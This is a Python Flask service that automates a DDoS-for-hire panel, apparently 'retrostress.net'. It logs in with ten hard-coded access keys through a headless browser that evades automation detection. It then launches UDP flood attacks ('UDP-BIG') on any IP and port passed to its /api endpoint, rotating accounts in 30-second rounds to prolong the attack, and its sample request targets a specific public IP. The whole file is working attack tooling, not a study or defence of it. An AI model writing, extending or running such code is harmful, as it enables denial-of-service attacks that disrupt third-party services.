
from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys

app = Flask(__name__)
task_queue = queue.Queue()

# ============ 10 RETROSTRESS ACCOUNTS ============
BASE_URL = "https://retrostress.net"

# Account credentials
ACCOUNTS = [
    {"username": "account1", "access_key": "5913fbaf604d4bb69ff178f3b23f34e2b21a58cccd7d4bd4ac15efdab8e7f654"},
    {"username": "account2", "access_key": "99f50555d85a450ea97a1b47d3c38cddee01b20298a546799329cb687475d3eb"},
    {"username": "account3", "access_key": "e444fe7bf68f4321ad2fddbe39b66dd9031f05a96e9e42bca46b6ca0cbbab322"},
    {"username": "account4", "access_key": "e8cc56eea74341ebbc8824e80f8a116e31023a9660594cea829cd67e2db5643e"},
    {"username": "account5", "access_key": "77ac43b99de64dd383ae598b4c3e48bc7ff29cef1d14409d96a96ba0fc08ec2d"},
    {"username": "account6", "access_key": "e793759eaa0a4301818990d88decfb1fabb323ba321b403188d3b02a7aa19c06"},
    {"username": "account7", "access_key": "2943c713ccd54601a6b7bdcddf14bc55548891642bb84bd89b5b367f553a6b5c"},
    {"username": "account8", "access_key": "96e18f76aedd432187ac1e6c7e2157fac44b74acfc8743dd8c64c1eb1cbbd78e"},
    {"username": "account9", "access_key": "46005d16f78b4a149163a654e0bfc4634b94c68940fb43cfb84730b7cab6c119"},
    {"username": "account10", "access_key": "2f8788691aa5448a888bb5205e3cd6ae8178e09b33c44a38a6352ddefca9b9e2"},
]

# Global drivers for each account
drivers = {}
waits = {}
current_account_index = 0
account_lock = threading.Lock()

def setup_browser():
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def init_account_session(account):
    """Initialize session for a single account"""
    try:
        driver = setup_browser()
        wait = WebDriverWait(driver, 30)
        
        driver.get(f"{BASE_URL}/auth")
        time.sleep(3)
        
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.send_keys(account["access_key"])
        time.sleep(1)
        
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        time.sleep(5)
        
        driver.get(f"{BASE_URL}/panel")
        time.sleep(3)
        
        print(f"[✓] {account['username']} ready")
        return driver, wait
        
    except Exception as e:
        print(f"[✗] {account['username']} failed: {e}")
        return None, None

def init_all_accounts():
    """Initialize all 10 accounts"""
    print("\n[*] Initializing 10 accounts...")
    
    for account in ACCOUNTS:
        driver, wait = init_account_session(account)
        if driver:
            drivers[account["username"]] = {
                "driver": driver,
                "wait": wait,
                "account": account,
                "busy": False
            }
    
    print(f"\n[✓] {len(drivers)}/10 accounts ready!")
    return len(drivers)

def clear_field(element):
    """Clear input field completely"""
    element.click()
    element.send_keys(Keys.CONTROL + "a")
    element.send_keys(Keys.BACKSPACE)
    time.sleep(0.2)

def launch_attack_from_account(account_data, target_ip, target_port, duration):
    """Launch attack using specific account"""
    driver = account_data["driver"]
    wait = account_data["wait"]
    account_name = account_data["account"]["username"]
    
    try:
        # Refresh panel
        driver.get(f"{BASE_URL}/panel")
        time.sleep(2)
        
        # Remove overlays
        driver.execute_script("""
            var overlays = document.querySelectorAll('.mud-overlay');
            overlays.forEach(el => el.remove());
        """)
        time.sleep(0.5)
        
        # Fill IP
        ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
        clear_field(ip_input)
        ip_input.send_keys(target_ip)
        
        # Fill Port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        clear_field(port_input)
        port_input.send_keys(str(target_port))
        time.sleep(0.3)
        
        # Select UDP
        udp_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP')]")
        for btn in udp_btns:
            if "UDP" in btn.text:
                driver.execute_script("arguments[0].click();", btn)
                break
        time.sleep(0.3)
        
        # Select method
        method_inputs = driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
        if method_inputs:
            clear_field(method_inputs[0])
            method_inputs[0].send_keys("UDP-BIG")
            time.sleep(0.3)
            method_inputs[0].send_keys(Keys.ENTER)
        time.sleep(0.3)
        
        # Set duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            clear_field(duration_inputs[1])
            duration_inputs[1].send_keys(str(duration))
        time.sleep(0.5)
        
        # Click execute
        execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
        time.sleep(0.3)
        driver.execute_script("arguments[0].click();", execute_btn)
        
        print(f"[✓] {account_name}: Attack sent to {target_ip}:{target_port} for {duration}s")
        return True
        
    except Exception as e:
        print(f"[✗] {account_name}: Attack failed - {e}")
        return False

def worker():
    """Background thread that manages attacks using round-robin accounts"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        # Calculate rounds (30 seconds each)
        rounds = max(1, int(total_time) // 30)
        
        for round_num in range(rounds):
            print(f"\n[*] Round {round_num + 1}/{rounds}")
            
            # Get available account (round-robin)
            with account_lock:
                available_accounts = [a for a in drivers.values() if not a["busy"]]
                if not available_accounts:
                    print("[!] No accounts available, waiting...")
                    time.sleep(5)
                    continue
                
                account_data = available_accounts[0]
                account_data["busy"] = True
            
            try:
                # Launch attack with this account
                success = launch_attack_from_account(account_data, target_ip, target_port, 30)
                
                if success:
                    print(f"[✓] Round {round_num + 1} complete")
                    # Wait for attack to run (30 seconds)
                    if round_num < rounds - 1:
                        print(f"[*] Waiting 30 seconds for next round...")
                        time.sleep(30)
                else:
                    print(f"[✗] Round {round_num + 1} failed")
                    
            finally:
                account_data["busy"] = False
            
            # Small delay between accounts
            time.sleep(1)
        
        task_queue.task_done()
        print("\n" + "="*60)
        print("TASK COMPLETE")
        print("="*60)

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not requested_time:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        duration = int(requested_time)
        port_int = int(port)
    except:
        return jsonify({"status": "error", "message": "Port and time must be numbers"}), 400
    
    task_queue.put((ip, port, duration))
    rounds = max(1, duration // 30)
    
    return jsonify({
        "status": "queued",
        "message": f"Attack added to queue - Will use {len(drivers)} accounts",
        "ip": ip,
        "port": port,
        "duration": duration,
        "rounds": rounds,
        "accounts_available": len(drivers),
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "accounts_ready": len(drivers),
        "queue_size": task_queue.qsize()
    })

@app.route('/accounts', methods=['GET'])
def accounts_status():
    """Check status of all accounts"""
    account_status = []
    for name, data in drivers.items():
        account_status.append({
            "username": name,
            "busy": data["busy"]
        })
    return jsonify({
        "total_accounts": len(drivers),
        "accounts": account_status
    })

if __name__ == "__main__":
    print("="*60)
    print("10-ACCOUNT RETROSTRESS API (SIMPLE VERSION)")
    print("="*60)
    
    # Initialize all accounts
    if init_all_accounts() == 0:
        print("[-] No accounts initialized!")
        sys.exit(1)
    
    # Start worker thread
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=34.0.11.181&port=14191&time=180'")
    print("   curl 'http://localhost:5001/health'")
    print("   curl 'http://localhost:5001/accounts'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)